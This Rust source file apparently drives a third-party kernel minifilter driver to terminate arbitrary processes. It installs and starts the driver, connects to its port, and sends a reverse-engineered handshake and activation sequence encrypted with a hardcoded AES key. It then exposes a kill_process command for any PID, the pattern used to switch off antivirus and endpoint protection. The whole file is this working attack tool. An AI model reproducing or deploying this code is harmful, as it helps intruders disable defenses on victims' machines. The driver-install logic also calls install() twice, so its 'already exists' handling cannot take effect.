use crate::minifilter::{MinifilterConfig, MinifilterManager};
use crate::utils::{to_wide_chars, StartType};
use std::io;
use std::path::Path;
use std::ptr::{null, null_mut};
use windows_sys::Win32::Foundation::{CloseHandle, HANDLE, S_OK};
use windows_sys::Win32::Storage::InstallableFileSystems::{
    FilterConnectCommunicationPort, FilterSendMessage,
};

use aes::Aes256;
use aes::cipher::{BlockCipherEncrypt, KeyInit};

const PORT_NAME: &str = "\\{39341D19-B97D-4969-ADCE-4C7E934FDF49}";

const AES_KEY: &[u8; 32] = b"UOv&NoA&C&OkWRh%Ezp4OgRX_ke$R4QH";

/// Encrypt data using AES-256 in ECB mode with PKCS#7 padding.
fn aes_encrypt(data: &[u8]) -> Vec<u8> {
    let cipher = Aes256::new(AES_KEY.into());

    let pos = data.len();
    let rem = 16 - (pos % 16);

    let mut buf = vec![0u8; pos + rem];
    buf[..pos].copy_from_slice(data);

    for byte in buf.iter_mut().skip(pos) {
        *byte = rem as u8;
    }

    let (blocks, remainder) = buf.as_chunks_mut::<16>();
    debug_assert!(remainder.is_empty());
    for block in blocks {
        cipher.encrypt_block(block.into());
    }

    buf
}

pub struct UsafeClient {
    driver_manager: MinifilterManager,
    h_port: HANDLE,
}

impl UsafeClient {
    /// Create a new UsafeClient instance by installing and starting the driver, then connecting to the communication port.
    pub fn new(service_name: &str, driver_path: impl AsRef<Path>) -> io::Result<Self> {
        let path = driver_path.as_ref();
        if !path.exists() {
            return Err(io::Error::new(
                io::ErrorKind::NotFound,
                format!("Driver file not found: {:?}", path),
            ));
        }

        // Install and start the driver
        let config =
            MinifilterConfig::new(service_name, path, "220000").with_start_type(StartType::Demand);
        let driver_manager = MinifilterManager::new(config);

        driver_manager.install()?;

        // check if the driver is already installed, if not start it
        match driver_manager.install() {
            Ok(_) => {
                println!("Driver installed");
            }
            Err(e) => {
                if e.raw_os_error() != Some(1073) {
                    return Err(e);
                }
                println!("[*] Service already exists, reusing...");
            }
        }

        // check if the driver is already running, if not start it
        match driver_manager.start() {
            Ok(_) => {
                println!("Driver started");
            }           
            Err(e) =>  {
            // 1056 = ERROR_SERVICE_ALREADY_RUNNING
            // If the service is already running, we can ignore this error and proceed to connect to the driver.
            if e.raw_os_error() != Some(1056) {
                let _ = driver_manager.uninstall();
                return Err(e);
            }
            }
        }
        println!("[+] Driver installed and started");

        match Self::connect_and_handshake() {
            Ok(h_port) => Ok(Self {
                driver_manager,
                h_port,
            }),
            Err(e) => {
                let _ = driver_manager.uninstall();
                Err(e)
            }
        }
    }

    fn connect_and_handshake() -> io::Result<HANDLE> {
        unsafe {
            // connect to port
            let port_name_wide = to_wide_chars(PORT_NAME);
            let mut h_port: HANDLE = null_mut();
            let status = FilterConnectCommunicationPort(
                port_name_wide.as_ptr(),
                0,
                null(),
                0,
                null(),
                &mut h_port,
            );
            if status != S_OK {
                return Err(io::Error::other(format!(
                    "FilterConnectCommunicationPort failed: 0x{:08X}",
                    status
                )));
            }
            println!("[+] Connected to port");

            // send handshake
            let mut handshake = Vec::with_capacity(36);
            handshake.extend_from_slice(&0x55484C4Fu32.to_le_bytes()); // OLHU
            handshake.extend_from_slice(&0x55465345u32.to_le_bytes()); // ESFU
            handshake.extend_from_slice(&0x00000007u32.to_le_bytes());
            handshake.extend_from_slice(&0x0000000220260824u64.to_le_bytes());
            handshake.extend_from_slice(&0x0000006Fu32.to_le_bytes()); // 111
            handshake.extend_from_slice(&0xC29EEA01u32.to_le_bytes());
            handshake.extend_from_slice(&0x0000000000000000u64.to_le_bytes());

            let (status_hs, _) = Self::send_raw(h_port, &handshake, 64);
            if status_hs != S_OK {
                CloseHandle(h_port);
                return Err(io::Error::other(format!(
                    "Handshake failed: 0x{:08X}",
                    status_hs
                )));
            }

            // send active command
            let mut activate_cmd = [0u8; 16];
            activate_cmd[0..4].copy_from_slice(&0x7576u32.to_le_bytes());
            let (status_act, _) = Self::send_raw(h_port, &activate_cmd, 64);
            if status_act != S_OK {
                CloseHandle(h_port);
                return Err(io::Error::other(format!(
                    "Activate failed: 0x{:08X}",
                    status_act
                )));
            }

            Ok(h_port)
        }
    }

    /// Kill a process by its PID.
    /// This function sends a kill command to the driver, which will terminate the specified process.
    pub fn kill_process(&self, target_pid: u32) -> io::Result<()> {
        let mut kill_cmd = [0u8; 12];
        kill_cmd[0..4].copy_from_slice(&0x757Bu32.to_le_bytes());
        kill_cmd[4..8].copy_from_slice(&target_pid.to_le_bytes());
        kill_cmd[8..12].copy_from_slice(&0u32.to_le_bytes());

        // send kill command
        let (status, _) = Self::send_raw(self.h_port, &kill_cmd, 64);
        if status == S_OK {
            Ok(())
        } else {
            Err(io::Error::other(format!(
                "Kill command failed for PID {}: 0x{:08X}",
                target_pid, status
            )))
        }
    }

    /// Send raw data to the driver and receive a response.
    /// The input data is encrypted using AES-256 before sending.
    fn send_raw(h_port: HANDLE, input: &[u8], out_cap: usize) -> (i32, Vec<u8>) {
        // Encrypt the input data using AES-256 before sending it to the driver
        let cipher = aes_encrypt(input);
        let mut out_buf = vec![0u8; out_cap];
        let mut bytes_returned: u32 = 0;

        unsafe {
            let status = FilterSendMessage(
                h_port,
                cipher.as_ptr() as *const _,
                cipher.len() as u32,
                out_buf.as_mut_ptr() as *mut _,
                out_cap as u32,
                &mut bytes_returned,
            );

            if status == S_OK {
                out_buf.truncate(bytes_returned as usize);
                (status, out_buf)
            } else {
                (status, Vec::new())
            }
        }
    }
}

/// Drop implementation for UsafeClient to ensure proper cleanup of resources.
impl Drop for UsafeClient {
    fn drop(&mut self) {
        unsafe {
            if !self.h_port.is_null() {
                CloseHandle(self.h_port);
                println!("[*] Port closed");
            }
        }

        if let Err(e) = self.driver_manager.uninstall() {
            println!("[!] Warning: Failed to uninstall driver: {}", e);
        } else {
            println!("[*] Driver uninstalled automatically");
        }
    }
}
